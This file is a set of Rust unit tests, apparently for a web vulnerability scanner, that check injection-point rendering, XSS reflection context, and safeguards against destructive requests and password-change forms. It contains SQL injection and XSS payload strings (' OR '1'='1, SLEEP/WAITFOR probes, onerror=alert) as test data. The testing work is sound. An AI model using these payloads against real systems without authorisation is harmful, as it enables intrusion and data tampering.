            "https://a.example:8443?next=/login",
            "a.example:8443#/login",
        ] {
            assert_eq!(
                (host_of(url), path_only(url)),
                ("a.example:8443".to_string(), String::new()),
                "{url}"
            );
        }
        let whole = "https://a.example/x/login?next=/y";
        assert_eq!(host_of(whole), "a.example");
        assert_eq!(path_only(whole), "/x/login");
    }

    #[test]
    fn json_body_keeps_baseline_fields_typed_and_fuzzes_as_string() {
        // name (string, fuzzed) + ownerId (integer) + enabled (boolean) + tags (array).
        let site = Site {
            query: Vec::new(),
            method: "POST".into(),
            url: "https://api.x/pets".into(),
            loc: Loc::BodyJson,
            param: "name".into(),
            base_value: "test".into(),
            body: vec![
                ("name".into(), "test".into(), Some("string".into())),
                ("ownerId".into(), "1".into(), Some("integer".into())),
                ("enabled".into(), "true".into(), Some("boolean".into())),
                ("tags".into(), "[]".into(), Some("array".into())),
            ],
            path_idx: 0,
        };
        let (_url, body) = site.render("' OR '1'='1");
        let (raw, ct) = body.expect("json body");
        assert_eq!(ct, "application/json");
        let v: Value = serde_json::from_str(&raw).unwrap();
        // fuzzed field is the payload string
        assert_eq!(v["name"], Value::String("' OR '1'='1".into()));
        // baseline fields keep their declared JSON types
        assert_eq!(v["ownerId"], Value::from(1i64));
        assert_eq!(v["enabled"], Value::Bool(true));
        assert_eq!(v["tags"], serde_json::json!([]));
    }
}

#[cfg(test)]
mod hint_tests {
    use super::*;

    #[test]
    fn a_one_letter_hint_does_not_match_every_word_containing_it() {
        // REDIRECT_HINT carries "u", "r" and "to". Substring matching made
        // these three redirect parameters, and the class paid four requests a
        // site for each of them on every target.
        for name in ["username", "password", "author", "quantity"] {
            assert!(
                !hint_matches(name, REDIRECT_HINT),
                "{name} should not read as a redirect parameter"
            );
        }
    }

    #[test]
    fn the_parameters_the_list_is_for_still_match() {
        for name in ["url", "redirect_uri", "returnto", "next", "goto", "page"] {
            assert!(hint_matches(name, REDIRECT_HINT), "{name} should match");
        }
        // And a genuinely short one, spelled exactly.
        assert!(hint_matches("to", REDIRECT_HINT));
        assert!(hint_matches("u", REDIRECT_HINT));
    }

    #[test]
    fn ssrf_hints_are_words_and_behave_the_same() {
        assert!(hint_matches("callback_url", SSRF_HINT));
        assert!(!hint_matches("firstname", SSRF_HINT));
    }

    #[test]
    fn a_login_form_is_still_tested() {
        // The single best SQL injection target in most applications. Skipping it
        // would cost more than the guard saves.
        for names in [
            vec!["username".to_string(), "password".to_string()],
            vec![
                "user".to_string(),
                "passwd".to_string(),
                "Login".to_string(),
            ],
            vec!["user".to_string(), "pwd".to_string()],
            vec!["log".to_string(), "pass".to_string()],
            // The same field in the query and in the body is one field.
            vec!["pwd".to_string(), "pwd".to_string()],
            vec!["client_secret".to_string(), "password".to_string()],
            vec!["oauth2[client_secret]".to_string()],
            vec![
                "email".to_string(),
                "password".to_string(),
                "remember".to_string(),
            ],
        ] {
            assert!(!changes_a_credential(&names), "{names:?}");
        }
    }

    #[test]
    fn a_method_that_destroys_is_not_a_test() {
        // Measured against Memos: one DELETE endpoint in the list, 118 requests,
        // and the record was gone. The pass noticed afterwards and said the
        // endpoint "does not answer the way it did before", which is worth
        // having and is not the same as not doing it.
        for m in ["DELETE", "PUT", "PATCH", "delete", "Patch"] {
            assert!(destroys_a_resource(m), "{m} overwrites or destroys");
        }
        // POST stays. It is the main injection surface, forms and search and
        // login, and what it creates is usually recoverable. Gating it would
        // trade most of this engine's value for safety it does not need.
        // QUERY stays because reading with a body is the whole point of it.
        for m in ["GET", "POST", "HEAD", "OPTIONS", "QUERY", "post", "query"] {
            assert!(!destroys_a_resource(m), "{m} must still be tested");
        }
    }

    fn resp_with(ct: Option<&str>) -> Resp {
        Resp {
            status: 200,
            body: "<img src=x onerror=alert(1)>".to_string(),
            elapsed_ms: 1,
            location: None,
            headers: ct
                .map(|v| vec![("content-type".to_string(), v.to_string())])
                .unwrap_or_default(),
        }
    }

    #[test]
    fn a_value_handed_back_in_a_cookie_is_not_stored() {
        let with = |hs: Vec<(&str, &str)>| Resp {
            status: 200,
            body: String::new(),
            elapsed_ms: 1,
            location: None,
            headers: hs
                .into_iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect(),
        };
        // The shape that was being reported as stored XSS: the application
        // puts the value in a cookie and the client sends it back.
        assert!(sets_cookie_with(
            &with(vec![(
                "set-cookie",
                "lang=cfx12z5'><img src=x onerror=alert(cfx12z5)>; path=/"
            )]),
            "cfx12z5"
        ));
        // Case does not matter; a target may normalise what it stores.
        assert!(sets_cookie_with(
            &with(vec![("set-cookie", "L=CFX12Z5")]),
            "cfx12z5"
        ));
        // A cookie that carries something else is not our footprint.
        assert!(!sets_cookie_with(
            &with(vec![("set-cookie", "session=abc123; HttpOnly")]),
            "cfx12z5"
        ));
        // Nor is the marker appearing anywhere other than a Set-Cookie: in the
        // body it is the finding.
        assert!(!sets_cookie_with(
            &with(vec![("content-type", "text/html"), ("x-echo", "cfx12z5")]),
            "cfx12z5"
        ));
        assert!(!sets_cookie_with(&with(vec![]), "cfx12z5"));
    }

    #[test]
    fn the_cap_falls_on_endpoints_with_nowhere_to_inject() {
        // The ordering that decides what a truncated pass actually tests.
        // ambulo's crawl of xssmaze returns 2328 endpoints and 1259 of them carry
        // no parameter, so in discovery order half of a 300-endpoint budget
        // went on endpoints with no injection surface.
        let ep = |url: &str, params: Vec<&str>, body: Vec<&str>| InjEndpoint {
            method: "GET".into(),
            url: url.into(),
            params: params.into_iter().map(String::from).collect(),
            body: body
                .into_iter()
                .map(|n| BodyField {
                    name: n.into(),
                    value: "1".into(),
                    ty: None,
                })
                .collect(),
            body_type: "form".into(),
            path_params: Vec::new(),
        };
        let injectable = |e: &InjEndpoint| {
            !e.params.is_empty()
                || !e.body.is_empty()
                || !e.path_params.is_empty()
                || !query_param_names(&e.url).is_empty()
        };
        // A declared param, a body field, and a param already in the URL all
        // count. A bare path does not.
        assert!(injectable(&ep("http://h/a", vec!["q"], vec![])));
        assert!(injectable(&ep("http://h/a", vec![], vec!["note"])));
        assert!(injectable(&ep("http://h/a?q=1", vec![], vec![])));
        assert!(!injectable(&ep("http://h/a", vec![], vec![])));
        assert!(!injectable(&ep("http://h/a#frag", vec![], vec![])));

        let mut list = vec![
            ep("http://h/bare1", vec![], vec![]),
            ep("http://h/q?x=1", vec![], vec![]),
            ep("http://h/bare2", vec![], vec![]),
            ep("http://h/p", vec!["id"], vec![]),
            ep("http://h/bare3", vec![], vec![]),
        ];
        list.sort_by_key(|e| !injectable(e));
        let urls: Vec<&str> = list.iter().map(|e| e.url.as_str()).collect();
        assert_eq!(
            urls,
            vec![
                "http://h/q?x=1",
                "http://h/p",
                "http://h/bare1",
                "http://h/bare2",
                "http://h/bare3"
            ],
            "injectable first, and stable within each group so a caller that \
             ordered its list on purpose keeps that order"
        );
    }

    #[test]
    fn a_read_back_request_carries_nothing() {
        // The oracle for stored XSS is a request with no payload in it, so the
        // query has to go. Leaving it on would ask the endpoint to reflect the
        // payload again and call the answer storage.
        for (url, want) in [
            ("http://h/x/", "http://h/x/"),
            ("http://h/x/?q=%3Cimg%3E", "http://h/x/"),
            ("http://h/x/?a=1&b=2", "http://h/x/"),
            ("http://h/x#frag", "http://h/x"),
            ("http://h/x/?q=1#frag", "http://h/x/"),
            ("http://h", "http://h"),
        ] {
            assert_eq!(read_back_url(url), want, "{url}");
        }
    }

    #[test]
    fn where_a_reflection_landed_decides_whether_it_is_a_handler() {
        let at = |hay: &str| {
            let i = hay.find("HERE").expect("marker");
            attr_spot(hay, i)
        };
        // Not in a tag. These are the ones a bare `onmouseover=` payload
        // reports without the position check, and 72 of xssmaze's endpoints
        // are this shape: an echoed value in text.
        for hay in [
            "<div>HERE</div>",
            "<p class=\"a\">x</p> HERE",
            "plain HERE text",
            "<!-- HERE -->",
            "</div HERE",
            "<3 HERE",
            "HERE",
        ] {
            assert_eq!(at(hay), Spot::Elsewhere, "{hay}");
        }
        // In the attribute area with nothing open: an injected onX= is a new
        // attribute on that element.
        for hay in [
            "<div HERE>",
            "<input type=text HERE >",
            "<a href=/x HERE",
            "<img src=a alt=b HERE",
            // A closed value before the slot leaves nothing open.
            "<div class=\"a\" HERE>",
            "<div class='a' HERE>",
        ] {
            assert_eq!(at(hay), Spot::Unquoted, "{hay}");
        }
        // Inside a value: an injected onX= is more text in the value, and the
        // quote has to be closed first.
        assert_eq!(at("<input value=\"HERE\">"), Spot::Quoted('"'));
        assert_eq!(at("<div class='HERE'>"), Spot::Quoted('\''));
        assert_eq!(at("<meta content=\"a HERE b\">"), Spot::Quoted('"'));
        // The attribute's own quote, not an inner one. In
        // `<div onclick="handle('HERE` a single quote closes the JS string and
        // leaves the value, so the attribute quote is the double. xssmaze's
        // edge-level4 and scriptgadget-level5 are exactly this.
        assert_eq!(at("<div onclick=\"handle('HERE')\">"), Spot::Quoted('"'));
        assert_eq!(at("<div onclick='handle(\"HERE\")'>"), Spot::Quoted('\''));
        // A multi-byte character before the slot must not panic or shift the
        // answer, since the walk is over bytes.
        assert_eq!(at("<div title=\"café HERE\">"), Spot::Quoted('"'));
        assert_eq!(at("<div>café HERE</div>"), Spot::Elsewhere);
        // An index that is not a character boundary, or past the end, is not a
        // position in a tag.
        assert_eq!(attr_spot("<div title=\"é\">", 13), Spot::Elsewhere);
        assert_eq!(attr_spot("<div ", 99), Spot::Elsewhere);
    }

    #[test]
    fn only_a_response_something_runs_is_an_xss() {
        // Two ways to execute: parsed as a document, or loaded as a script.
        for ct in [
            "text/html",
            "text/html;charset=UTF-8",
            "TEXT/HTML; charset=utf-8",
            "application/xhtml+xml",
            "image/svg+xml",
            "application/xml",
            "text/xml",
            // JSONP: included with a script tag and run, whatever its bytes
            // look like as markup. Suppressing these cost four true positives.
            "application/javascript",
            "text/javascript",
        ] {
            assert!(executes_in_browser(&resp_with(Some(ct))), "{ct} executes");
        }
        // A tag reflected raw into something nothing parses as a document is
        // not an XSS. xssmaze's bugbounty-level10 is exactly this and is a
        // precision control: an HTML body served as application/json.
        for ct in [
            "application/json",
            "text/plain",
            "text/plain;charset=UTF-8",
            "text/csv",
            "application/pdf",
            "image/png",
            "application/octet-stream",
        ] {
            assert!(!executes_in_browser(&resp_with(Some(ct))), "{ct} does not");
        }
        // No content type, or an empty one, means the browser sniffs it, and
        // it sniffs an HTML body as HTML. Permissive on purpose.
        assert!(executes_in_browser(&resp_with(None)));
        assert!(executes_in_browser(&resp_with(Some(""))));
    }

    #[test]
    fn the_accept_header_decides_what_the_content_type_is() {
        // Not a test of our code, a note about why it has to send a browser's
        // Accept header, kept next to the gate it would otherwise defeat.
        //
        // VulnerableApp's ErrorBasedSQLInjection levels answer the same
        // request with text/plain to a bare client and text/html to a browser,
        // and they reflect the payload raw either way. Asked without an Accept
        // header, all four look like a non-executing reflection and are
        // suppressed; asked the way a victim's browser asks, all four are a
        // live XSS. The content type is a property of the request, so the
        // oracle has to ask the question a victim would ask.
        //
        // A hand check with curl said these four were false positives. They
        // are not, and this is the test that would have said so first.
        let plain = resp_with(Some("text/plain;charset=UTF-8"));
        let html = resp_with(Some("text/html;charset=UTF-8"));
        assert!(!executes_in_browser(&plain));
        assert!(executes_in_browser(&html));
    }

    #[test]
    fn a_method_nobody_named_needs_asking_first() {
        // This is an allowlist, not a denylist of the three destructive verbs,
        // and the distinction only started to matter when the request builder
        // stopped turning every unrecognised method into a GET. While it did,
        // a denylist was safe by accident: a verb nobody had listed could not
        // reach the target as itself. Now it can, so anything outside the
        // read-only set waits for `test_writes`.
        // Six WebDAV verbs, one cache verb that drops objects, and three vendor
        // verbs seen in the wild. Named in a sentence rather than in trailing
        // comments because rustfmt breaks a commented array one item per line.
        for m in [
            "MOVE",
            "COPY",
            "LOCK",
            "UNLOCK",
            "MKCOL",
            "PROPPATCH",
            "PURGE",
            "WIPE",
            "RESET",
            "TRUNCATE",
        ] {
            assert!(
                destroys_a_resource(m),
                "{m} is not a method we know is a read, so it needs asking"
            );
        }
    }

    #[test]
    fn a_payload_that_can_touch_other_rows_is_told_from_one_that_narrows() {
        for p in [
            " OR 1=1",
            "' or '1'='1",
            "/**/OR/**/1=1",
            " AND 1=1-- -",
            "' AND SLEEP(5)#",
            ";WAITFOR DELAY '0:0:5'",
            ";",
        ] {
            assert!(reaches_more_rows(p), "{p:?}");
        }
        for p in [
            " AND 1=1",
            "/**/AND/**/1=2",
            "' AND '1'='1",
            " AND SLEEP(5)",
            "' cfx '",
            "|",
        ] {
            assert!(!reaches_more_rows(p), "{p:?}");
        }
    }

    #[test]
    fn a_list_of_ids_is_told_from_one_value() {
        let site = |param: &str, value: &str, ty: Option<&str>| Site {
            method: "POST".into(),
            url: "http://shop.test/remove".into(),
            loc: Loc::BodyForm,
            param: param.into(),
            base_value: value.into(),
            body: vec![(param.into(), value.into(), ty.map(String::from))],
            query: Vec::new(),
            path_idx: 0,
        };
        for (param, value, ty) in [
            ("ids", "5", None),
            ("itemIds", "5", None),
            ("id[]", "5", None),
            ("id[0]", "5", None),
            ("remove", "5, 6", None),
            ("remove", "", Some("array")),
        ] {
            assert!(site(param, value, ty).holds_a_list(), "{param}={value}");
        }
        for (param, value, ty) in [
            ("id", "5", None),
            ("user[name]", "5", None),
            ("note", "one, and then another", None),
            ("amount", ",", None),
            ("id", "5", Some("integer")),
        ] {
            assert!(!site(param, value, ty).holds_a_list(), "{param}={value}");
        }
    }

    #[test]
    fn only_a_post_waits_for_writes_before_it_reaches_more_rows() {
        for m in ["GET", "get", "HEAD", "OPTIONS", "QUERY", ""] {
            assert!(may_reach_more_rows(m, false), "{m:?} reads");
        }
        for m in ["POST", "post", "DELETE", "MOVE"] {
            assert!(!may_reach_more_rows(m, false), "{m:?} may write");
            assert!(may_reach_more_rows(m, true), "{m:?} with writes enabled");
        }
    }

    #[test]
    fn a_change_form_is_not_submitted() {
        // The exact endpoint that set DVWA's admin password to the crawl's own
        // sample value, and the shapes it appears in elsewhere.
        let cases = [
            vec![
                "password_new".to_string(),
                "password_conf".to_string(),
                "Change".to_string(),
            ],
            vec!["new_password".to_string(), "confirm_password".to_string()],
            vec!["password".to_string(), "password_confirmation".to_string()],
            vec!["password1".to_string(), "password2".to_string()],
            vec!["newPassword".to_string()],
            // WordPress' profile form, and the short names other forms use.
            vec![
                "pass1".to_string(),
                "pass1-text".to_string(),
                "pass2".to_string(),
                "email".to_string(),
            ],
            vec!["new_pwd".to_string(), "confirm_pwd".to_string()],
            vec!["pwd1".to_string(), "pwd2".to_string()],
            vec!["pw1".to_string(), "pw2".to_string()],
            vec!["newPass".to_string()],
            vec!["passphrase".to_string(), "passphrase_again".to_string()],
            // Drupal's account form, and pairs that differ by a prefix or a number alone.
            vec![
                "mail".to_string(),
                "pass[pass1]".to_string(),
                "pass[pass2]".to_string(),
            ],
            vec!["user[pass2]".to_string()],
            vec!["pass1".to_string(), "pass3".to_string()],
            vec!["pwd".to_string(), "repwd".to_string()],
            vec!["user[pass]".to_string(), "user[repass]".to_string()],
            vec!["password".to_string(), "cpassword".to_string()],
            vec!["password".to_string(), "re_password".to_string()],
            vec!["userPw".to_string(), "userRpw".to_string()],
            // Symfony's, and a second one that says password in another way.
            vec![
                "change_password_form[plainPassword][first]".to_string(),
                "change_password_form[plainPassword][second]".to_string(),
            ],
            vec!["password".to_string(), "password_check".to_string()],
            vec!["password".to_string(), "repass".to_string()],
            vec!["password".to_string(), "cpass".to_string()],
            vec!["old_password".to_string(), "password".to_string()],
            vec!["password".to_string(), "currentPassword".to_string()],
        ];
        for names in cases {
            assert!(changes_a_credential(&names), "{names:?}");
        }
    }

    #[test]
    fn a_sign_in_is_not_a_change_form() {
        for names in [
            vec!["username", "password", "client_secret"],
            vec!["email", "current_password"],
            vec!["login[password][first]", "username"],
            vec!["password", "secret"],
        ] {
            let names: Vec<String> = names.into_iter().map(str::to_string).collect();
            assert!(!changes_a_credential(&names), "{names:?}");
        }
    }

    #[test]
    fn an_endpoint_with_no_secret_is_never_skipped() {
        let names = vec!["id".to_string(), "Submit".to_string(), "page".to_string()];
        assert!(!changes_a_credential(&names));
    }

    #[test]
    fn the_rate_limit_burst_cannot_lock_a_real_account() {
        let u = anonymise_query("http://h/login.php?username=admin&password=hunter2&Login=Login");
        assert!(u.contains("username=cfx-ratelimit-probe-"), "{u}");
        assert!(u.contains("example.invalid"), "{u}");
        // Everything else survives: the request still has to look like the real one.
        assert!(u.contains("password=hunter2"), "{u}");
        assert!(u.contains("Login=Login"), "{u}");
        assert!(u.starts_with("http://h/login.php?"), "{u}");
    }

    #[test]
    fn a_url_without_an_identity_is_left_alone() {
        let u = "http://h/auth/token?grant_type=client_credentials";
        assert_eq!(anonymise_query(u), u);
        assert_eq!(anonymise_query("http://h/login"), "http://h/login");
    }

    #[test]
    fn identity_fields_are_recognised_and_others_are_not() {
        for n in [
            "username",
            "user_name",
            "email",
            "login",
            "account",
            "user",
            "userId",
        ] {
            assert!(is_identity_field(n, "alice"), "{n}");
        }
        for n in ["password", "token", "otp", "redirect", "id", "user_agent"] {
            assert!(!is_identity_field(n, "alice"), "{n}");
        }
        // A submit control that repeats its own name is a button, not a person.
        assert!(!is_identity_field("Login", "Login"));
        assert!(!is_identity_field("login", "login"));
    }

    #[test]
    fn a_get_form_is_submitted_whole() {
        let site = Site {
            method: "GET".into(),
            url: "http://h/index.php?page=user-info.php".into(),
            query: vec![
                ("page".into(), "user-info.php".into()),
                ("username".into(), "1".into()),
                ("password".into(), "1".into()),
                ("user-info-php-submit-button".into(), "1".into()),
            ],
            loc: Loc::Query,
            param: "username".into(),
            base_value: "1".into(),
            body: Vec::new(),
            path_idx: 0,
        };
        let (url, _) = site.render("x'");
        // The payload is where it belongs.
        assert!(
            url.contains("username=x%27") || url.contains("username=x'"),
            "{url}"
        );
        // And the rest of the form went with it, which is what makes the
        // handler run at all.
        assert!(url.contains("user-info-php-submit-button="), "{url}");
        assert!(url.contains("password="), "{url}");
        // The routing parameter keeps the value it had, not a placeholder.
        assert!(url.contains("page=user-info.php"), "{url}");
    }

    #[test]
    fn an_endpoint_with_no_declared_fields_is_unchanged() {
        let site = Site {
            method: "GET".into(),
            url: "http://h/search?q=a".into(),
            query: vec![("q".into(), "a".into())],
            loc: Loc::Query,
            param: "q".into(),
            base_value: "a".into(),
            body: Vec::new(),
            path_idx: 0,
        };
        let (url, _) = site.render("b");
        assert_eq!(url, "http://h/search?q=b", "{url}");
    }

    #[test]
    fn credential_fields_are_identified_without_catching_neighbours() {
        for n in [
            "password",
            "user[password]",
            "user[password_confirmation]",
            "password_new",
            "passwd",
            "pwd",
            "client_secret",
            "pass1-text",
            "user[pass]",
            "passConfirm",
            "confirmpass",
            "new_pw",
            "cpw",
        ] {
            assert!(is_credential_field(n), "{n}");
        }
        for n in [
            "user[id]",
            "username",
            "email",
            "token",
            "id",
            "Change",
            "passenger2",
            "passport",
            "compass",
            "bypass_cache",
        ] {
            assert!(!is_credential_field(n), "{n}");
        }
    }

    #[test]
    fn dropping_a_parameter_leaves_the_rest_of_the_query() {
        let u = "http://h/v/csrf/?password_new=x&password_conf=x&Change=Change";
        let a = drop_param(u, "password_new");
        let b = drop_param(&a, "password_conf");
        assert_eq!(b, "http://h/v/csrf/?Change=Change");
        // A request with no password field cannot set a password, and the
        // submit control survives so the endpoint is still reachable.
        assert!(!b.contains("password"));
    }

    #[test]
    fn dropping_the_only_parameter_leaves_a_bare_url() {
        assert_eq!(
            drop_param("http://h/x?password=1", "password"),
            "http://h/x"
        );
        assert_eq!(drop_param("http://h/x", "password"), "http://h/x");
    }

    /// A name is one parameter however it is written, and a percent sign or a plus that is
    /// part of a name the URL has is not taken for an encoding.
    #[test]
    fn the_names_handed_in_are_those_the_url_has() {
        let url = "http://h/x?a%5Bb%5D=1&c%2Bd=2&e%2525=3";
        let given = ["a%5Bb%5D", "a[b]", "c+d", "c%2Bd", "e%25", "f+g"].map(String::from);
        assert_eq!(
            super::decoded_names(url, &given),
            ["a[b]", "c+d", "e%25", "f g"]
        );
    }
}
